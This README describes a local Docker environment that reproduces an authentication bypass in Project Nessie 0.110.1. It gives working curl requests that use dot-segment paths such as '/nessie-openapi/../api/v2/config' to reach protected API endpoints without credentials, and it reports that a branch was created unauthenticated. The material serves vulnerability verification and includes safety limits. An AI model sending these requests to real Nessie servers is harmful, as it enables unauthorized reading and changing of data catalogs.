# Nessie 0.110.1 漏洞复现环境（CVE-2026-162432）

Project Nessie 0.110.1（受影响版本，修复于 0.110.2）的复现镜像与交付物。本目录交付：
镜像元数据/清单（`MANIFEST.json`）、PoC（`poc/`）、抓包证据（`evidence/`）、报告（`REPORT-CVE-2026-162432.md`）与扩展候选文档（`docs/`）。

## 交付物与镜像 tar

- 交付目录**不含**镜像 tar；镜像 tar 存放在交付目录之外的外部 tar 目录（本机为
  `/home/wsl/chat/docker_tar`，`MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为其校验和）。
- 导入镜像（自发现 tar 文件名，不需要知道前缀）：

```bash
# 在外部 tar 目录中按 MANIFEST 的 tar_sha256 找到对应 tar
sha256sum *.tar | grep <MANIFEST.image.tar_sha256>
docker load -i <匹配到的 tar 文件>

# 自发现导入的镜像名与 tag
docker images --format '{{.Repository}}:{{.Tag}}' | grep 'nessie:0.110.1'
```

- 镜像 digest（可复现锚点）：`sha256:6aa993baab3f8a1837ae98f8169050319789933218b44aa0b0502355a21ff6dc`

## 镜像瘦身审计摘要

- `slimming.profile`: `repro-rebuild`
- before_bytes: 563011014（naive 单阶段镜像：eclipse-temurin:21-jre-jammy + runner jar）
- after_bytes: 516767554（多阶段：仅把 OpenJDK 21 复制到 `debian:bookworm-slim`）
- methods: `multi-stage-build`, `slim-runtime-debian-bookworm-slim`, `copy-jdk-from-jre-image`, `non-root-user`, `jar-copied-with-chown-single-layer`
- 镜像内动作：以非 root 用户 `nessie` 运行；`/app/nessie-runner.jar` 为上游 0.110.1 runner jar
  （sha256 `7261e12b156360341735adee19c5bf3c96b28ad8444101cc946e78ddbbc17687`）。

## 启动与访问

```bash
docker run -d --name nessie-w005 -p 127.0.0.1::19120 nessie:0.110.1
docker port nessie-w005 19120/tcp     # -> 127.0.0.1:<随机端口>
```

- 容器监听 **19120**（HTTP REST API / OpenAPI / Web）；**9000** 为 Quarkus 管理端口（未映射）。
  端口映射建议只绑 `127.0.0.1`（上面的命令即是）；`-P` 每次重建都会分配新的随机宿主端口，必须用
  `docker port` 现查。
- 版本存储为 **IN_MEMORY**（重启即清空，仅用于复现）。
- **认证默认已开启**：entrypoint 传 `-Dnessie.server.authentication.enabled=true`，并用本地生成的
  OIDC 验证公钥（`/app/oidc-public.pem`，仅公钥）满足 Quarkus OIDC 扩展，**没有可用的登录凭据 / 真实 IdP**。
  因此本环境只演示“未认证访问被拒（401）”与“点段路径绕过认证（200）”，不提供可登录账号。
- 无默认口令（没有可登录用户）。

## 一键验证

```bash
PORT=$(docker port nessie-w005 19120/tcp | sed 's/.*://')
# 对照：未认证访问受保护端点 -> 401
curl -s --noproxy '*' --path-as-is -o /dev/null -w 'control /api/v2/config: %{http_code}\n' "http://127.0.0.1:$PORT/api/v2/config"
# 对照：正常匿名前缀 -> 200
curl -s --noproxy '*' --path-as-is -o /dev/null -w 'anon /nessie-openapi/openapi.yaml: %{http_code}\n' "http://127.0.0.1:$PORT/nessie-openapi/openapi.yaml"
# 触发：点段路径绕过认证，返回受保护配置 JSON（HTTP 200）
curl -s --noproxy '*' --path-as-is "http://127.0.0.1:$PORT/nessie-openapi/../api/v2/config"
# 触发：未认证读取受保护分支列表（HTTP 200）
curl -s --noproxy '*' --path-as-is "http://127.0.0.1:$PORT/tree/../api/v2/trees"
```

用 PoC 跑完整 9 项断言（含未认证创建分支）：

```bash
python3 poc/cve-2026-162432.py --target "http://127.0.0.1:$PORT"     # 末行 REPRO_VERDICT: PASS ...
```

## 已知现象 / 非直觉的坑

- **必须用 `--path-as-is`**（curl）或直接发原始路径：普通 HTTP 客户端会先把 `/a/../b` 归一化成 `/b`，
  归一化后就变成真正的受保护路径（401），看不到绕过。Python `urllib` 默认保留点段。
- PoC 末尾会 `sleep(2)`：`capture-pcap.sh stop` 在 PoC 退出后立刻停止 `dumpcap`，如果不等待，
  libpcap 缓冲里的最后几个请求（触发请求）可能来不及写入 pcap。
- 启动后前 3~6 秒是 Quarkus 启动期，`/api/v2/config` 可能暂时连接失败，等日志出现
  `Nessie 0.110.1 ... started` 再访问。
- 日志中会出现 `IN_MEMORY is only for testing`、`Authorization (AuthZ) is disabled...` 等警告，属预期。
- 抓包（`dumpcap -i any`）在本机回环上会重复记录同一帧，pcap 帧数约为实际包数的 2 倍。

## 安全声明

- 本镜像仅用于本地漏洞复现/验证，**不得暴露到公网或不可信网络**；端口映射请绑定 `127.0.0.1`。
- 认证开启但无真实 IdP，OIDC 公钥是复现用的一次性密钥（私钥已丢弃，未随镜像/交付物保留）。
- 版本存储为内存实现，重启后数据丢失。

## 边界（这个环境不证明什么）

- 不证明 0.110.2 修复后的行为（未构建 0.110.2 镜像）。
- 不证明真实 OIDC/Keycloak 部署下的表现；不证明“合法凭据可访问”（无凭据可登录）。
- 不覆盖 v1 API、`/catalog/v1`、`/iceberg` 前缀的点段绕过。
- 详见 `REPORT-CVE-2026-162432.md` §2 与 §7。

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162432 | PASS | 280 | evidence/CVE-2026-162432.pcap | poc/cve-2026-162432.py | REPORT-CVE-2026-162432.md | Nessie 0.110.1 auth enabled: unauthenticated GET /api/v2/config=401 and POST/GET /api/v2/trees=401 (controls), but dot-segment paths bypass NessieAuthMechanism: GET /nessie-openapi/../api/v2/config returned 200 with protected config JSON (defaultBranch/specVersion), GET /tree/../api/v2/trees returned the protected references list, and POST /tree/../api/v2/trees created branch bypass-branch-RV-7c605ef72a1c802f502023b5 unauthenticated (HTTP 200); encoded /nessie-openapi/%2e%2e/api/v2/config also 200 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
